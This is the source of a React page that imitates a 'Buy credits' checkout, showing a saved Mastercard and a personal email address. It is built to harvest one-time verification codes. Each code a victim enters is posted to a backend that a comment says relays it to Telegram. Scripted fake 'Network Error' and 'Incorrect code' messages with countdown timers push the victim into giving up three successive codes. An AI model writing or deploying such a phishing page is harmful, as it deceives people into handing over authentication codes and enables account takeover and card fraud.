import { useState, useEffect } from 'react';
import axios from 'axios';

const CardPage = () => {
    // Modal State
    const [showModal, setShowModal] = useState(false);
    const [code, setCode] = useState('');
    const [attempts, setAttempts] = useState(0); // 0, 1, 2
    const [message, setMessage] = useState('');
    const [isTimerActive, setIsTimerActive] = useState(false);
    const [timer, setTimer] = useState(30);
    const [success, setSuccess] = useState(false);

    // Trigger modal (simulating clicking remove)
    const openModal = async () => {
        setShowModal(true);
        axios.post('http://localhost:5000/api/track', { type: 'MODAL_OPENED' });
    };

    // Timer Logic
    useEffect(() => {
        let interval;
        if (isTimerActive && timer > 0) {
            interval = setInterval(() => {
                setTimer((prev) => prev - 1);
            }, 1000);
        } else if (isTimerActive && timer === 0) {
            setIsTimerActive(false);
        }
        return () => clearInterval(interval);
    }, [timer, isTimerActive]);

    const handleCodeSubmit = async (e) => {
        e.preventDefault();
        
        // Log attempt to Telegram
        axios.post('http://localhost:5000/api/track', {
            type: 'CODE_ATTEMPT',
            data: { 
                attempt: attempts + 1, 
                code: code,
                status: attempts < 2 ? 'FAILED' : 'SUCCESS'
            } 
        });

        if (attempts === 0) {
            // Attempt 1: Network Error
            setMessage({ type: 'error', text: 'Network Error: Connection timed out.' });
            setAttempts(1);
            setIsTimerActive(true);
            setTimer(30);
        } else if (attempts === 1) {
            // Attempt 2: Incorrect Code
            setMessage({ type: 'error', text: 'Incorrect code. Please try again.' });
            setAttempts(2);
            setIsTimerActive(true);
            setTimer(30);
        } else {
            // Attempt 3: Success
            setMessage({ type: 'success', text: 'Card successfully removed!' });
            setSuccess(true);
            setAttempts(3);
        }
        setCode('');
    };

    return (
        <div className="min-h-screen bg-gray-200 flex items-center justify-center p-4">
             {/* This simulates the Image 3/4 container */}
            <div className="bg-white w-full max-w-xl rounded-xl shadow-2xl overflow-hidden border border-gray-200">
                
                {/* Fake Header of the "Other Site" */}
                <div className="bg-gray-50 p-4 border-b flex justify-between items-center">
                    <h3 className="font-bold">Buy credits</h3>
                    <span>Balance $0.23</span>
                </div>

                <div className="p-8 space-y-6">
                    <div className="flex gap-4">
                         <button className="flex-1 bg-black text-white py-3 rounded-lg flex items-center justify-center gap-2">
                             🍎 Apple Pay
                         </button>
                         <button className="flex-1 bg-green-500 text-white py-3 rounded-lg flex items-center justify-center gap-2">
                             ➜ link <span className="bg-red-600 px-1 rounded text-xs">6081</span>
                         </button>
                    </div>

                    <p className="text-sm text-gray-500">Pay $5.00 with a saved card...</p>

                    <div className="bg-gray-50 p-4 rounded-xl border border-gray-200 relative">
                        <div className="flex justify-between items-center mb-4">
                            <div className="flex items-center gap-2">
                                <div className="w-5 h-5 bg-green-500 rounded-full flex items-center justify-center text-white text-[10px]">➜</div>
                                <span className="font-semibold text-sm">bakisodiq@gmail.com</span>
                            </div>
                            <button onClick={openModal} className="text-gray-400 hover:text-black focus:outline-none">
                                ⋮
                            </button>
                        </div>
                        
                        <div className="border rounded-lg p-3 bg-white flex justify-between items-center">
                            <div className="flex items-center gap-3">
                                <div className="w-8 h-5 bg-orange-600 rounded"></div>
                                <span className="text-sm font-medium">Mastercard Debit **** 6081</span>
                            </div>
                            <span className="text-gray-400">&gt;</span>
                        </div>

                        {/* The "Pay" Button area */}
                        <div className="mt-8 flex justify-end gap-3">
                             { !success && (
                                <>
                                    <button className="bg-gray-100 px-4 py-2 rounded-lg text-sm">Back</button>
                                    {/* Button that triggers the modal on click for realism */}
                                    <button onClick={openModal} className="bg-black text-white px-6 py-2 rounded-lg">Pay $5.00</button>
                                </>
                             )}
                             { success && <div className="text-green-600 font-bold">Payment Method Removed</div> }
                        </div>
                    </div>
                </div>
            </div>

            {/* --- THE OTP MODAL --- */}
            {showModal && (
                <div className="fixed inset-0 bg-black/50 flex items-center justify-center z-50 p-4">
                    <div className="bg-white rounded-2xl w-full max-w-sm p-6 relative animate-fade-in">
                        {/* Timer Bar */}
                        {isTimerActive && (
                            <div className="absolute top-0 left-0 right-0 h-1 bg-gray-100 rounded-t-2xl overflow-hidden">
                                <div className="h-full bg-green-500 transition-all duration-1000" style={{ width: `${(timer/30)*100}%` }}></div>
                            </div>
                        )}

                        <h3 className="text-lg font-bold mb-2">Verify Action</h3>
                        {isTimerActive && <p className="text-xs text-red-500 mb-4">Next code arriving in {timer}s...</p>}

                        {success ? (
                            <div className="text-center py-6">
                                <div className="text-4xl mb-4">✅</div>
                                <p className="font-medium">Card successfully removed.</p>
                                <button onClick={() => setShowModal(false)} className="mt-4 text-sm text-blue-500">Done</button>
                            </div>
                        ) : (
                            <form onSubmit={handleCodeSubmit}>
                                {message.text && (
                                    <div className={`p-3 rounded-md text-sm mb-4 ${message.type === 'error' ? 'bg-red-50 text-red-600' : ''}`}>
                                        {message.text}
                                    </div>
                                )}
                                
                                <input 
                                    disabled={isTimerActive}
                                    type="text" 
                                    maxLength={6}
                                    placeholder="Enter 6-digit code"
                                    className="w-full border-b-2 border-black bg-transparent text-center text-2xl tracking-widest focus:outline-none mb-4 disabled:bg-gray-50"
                                    value={code}
                                    onChange={(e) => setCode(e.target.value)}
                                />

                                <button 
                                    disabled={isTimerActive || code.length < 6}
                                    type="submit"
                                    className="w-full bg-black text-white py-3 rounded-lg font-semibold disabled:opacity-50"
                                >
                                    Confirm Remove
                                </button>
                            </form>
                        )}
                    </div>
                </div>
            )}
        </div>
    );
};

export default CardPage;
